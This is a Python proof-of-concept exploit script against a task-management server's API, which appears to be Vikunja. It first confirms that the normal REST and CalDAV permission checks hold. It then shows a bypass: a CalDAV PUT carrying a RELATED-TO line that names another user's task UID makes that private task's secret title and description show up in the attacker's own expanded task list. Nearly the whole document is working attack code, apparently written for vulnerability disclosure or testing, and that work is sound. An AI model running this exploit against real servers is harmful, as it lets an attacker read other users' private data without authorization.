import sys, json, base64, uuid, urllib.request, urllib.error

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:3456"
API = BASE + "/api/v1"

def req(method, url, body=None, headers=None, raw=None):
    h = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    elif raw is not None:
        data = raw.encode()
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

def bearer(t): return {"Authorization": "Bearer " + t}
def basic(u, p): return {"Authorization": "Basic " + base64.b64encode(f"{u}:{p}".encode()).decode()}

def mkuser(prefix):
    name = prefix + uuid.uuid4().hex[:8]
    pw = "Pw-" + uuid.uuid4().hex
    st, b = req("POST", API + "/register", {"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201): fail(f"register {st} {b}")
    st, b = req("POST", API + "/login", {"username": name, "password": pw})
    if st != 200: fail(f"login {st} {b}")
    tok = json.loads(b)["token"]
    st, b = req("PUT", API + "/user/settings/token/caldav", headers=bearer(tok))
    if st not in (200, 201): fail(f"caldav token {st} {b}")
    return name, tok, json.loads(b)["token"]

def vtodo(uid, summary, desc="", extra=""):
    lines = ["BEGIN:VCALENDAR", "VERSION:2.0", "PRODID:-//proof//EN", "BEGIN:VTODO",
             f"UID:{uid}", "DTSTAMP:20260101T000000Z", f"SUMMARY:{summary}"]
    if desc: lines.append(f"DESCRIPTION:{desc}")
    if extra: lines.append(extra)
    lines += ["END:VTODO", "END:VCALENDAR", ""]
    return "\r\n".join(lines)

alice, atok, acd = mkuser("alice")
bob, btok, bcd = mkuser("bob")

SECRET = "SECRET-" + uuid.uuid4().hex
VUID = "victim-" + uuid.uuid4().hex

# Alice: private project + task with known UID (created through CalDAV)
st, b = req("PUT", API + "/projects", {"title": "Alice private"}, bearer(atok))
if st not in (200, 201): fail(f"alice project {st} {b}")
apid = json.loads(b)["id"]
st, b = req("PUT", f"{BASE}/dav/projects/{apid}/{VUID}.ics", headers={**basic(alice, acd), "Content-Type": "text/calendar"},
            raw=vtodo(VUID, SECRET + " title", SECRET + " description"))
if st not in (200, 201, 204): fail(f"alice caldav put {st} {b}")
st, b = req("GET", f"{API}/projects/{apid}/views", headers=bearer(atok))
aview = [v for v in json.loads(b) if v.get("view_kind") == "list"][0]["id"]
st, b = req("GET", f"{API}/projects/{apid}/views/{aview}/tasks", headers=bearer(atok))
atasks = [t for t in json.loads(b) if SECRET in t["title"]]
if not atasks: fail("alice task not found")
vid = atasks[0]["id"]
print(f"alice={alice} project={apid} task={vid} uid={VUID}")

# Bob: own project + task
st, b = req("PUT", API + "/projects", {"title": "Bob project"}, bearer(btok))
bpid = json.loads(b)["id"]
st, b = req("PUT", f"{API}/projects/{bpid}/tasks", {"title": "bob own task"}, bearer(btok))
btask = json.loads(b)["id"]
st, b = req("GET", f"{API}/projects/{bpid}/views", headers=bearer(btok))
bview = [v for v in json.loads(b) if v.get("view_kind") == "list"][0]["id"]

# ---- Controls: the permission rule holds on the normal paths ----
st, b = req("GET", f"{API}/tasks/{vid}", headers=bearer(btok))
print("control REST GET victim task:", st)
if st == 200 or SECRET in b: fail("control: REST read allowed")
st, b = req("PUT", f"{API}/tasks/{btask}/relations", {"other_task_id": vid, "relation_kind": "subtask"}, bearer(btok))
print("control REST create relation to victim task:", st)
if st in (200, 201) or SECRET in b: fail("control: REST relation allowed")
for path in (f"/dav/projects/{apid}/{VUID}.ics", f"/dav/projects/{bpid}/{VUID}.ics"):
    st, b = req("GET", BASE + path, headers=basic(bob, bcd))
    print(f"control CalDAV GET {path}:", st)
    if SECRET in b: fail("control: caldav read allowed")
st, b = req("GET", f"{API}/projects/{bpid}/views/{bview}/tasks?expand=subtasks", headers=bearer(btok))
print("control bob list (expand=subtasks) before:", st, "secret visible:", SECRET in b)
if SECRET in b: fail("control: secret visible before exploit")

# ---- Gap: CalDAV PUT with RELATED-TO pointing at the victim UID ----
BUID = "bob-" + uuid.uuid4().hex
st, b = req("PUT", f"{BASE}/dav/projects/{bpid}/{BUID}.ics", headers={**basic(bob, bcd), "Content-Type": "text/calendar"},
            raw=vtodo(BUID, "bob parent", extra=f"RELATED-TO;RELTYPE=CHILD:{VUID}"))
print("gap: bob CalDAV PUT with RELATED-TO victim uid:", st)

st, b = req("GET", f"{API}/projects/{bpid}/views/{bview}/tasks?expand=subtasks", headers=bearer(btok))
print("gap: bob list (expand=subtasks):", st)
leaked = None
if st == 200:
    for t in json.loads(b):
        if t.get("id") == vid:
            leaked = t
if leaked and SECRET in leaked.get("title", "") and SECRET in leaked.get("description", ""):
    print("LEAKED victim task:", json.dumps({k: leaked.get(k) for k in ("id", "project_id", "title", "description")}))
    print("PROOF: OK")
    sys.exit(0)
fail("victim task not leaked")
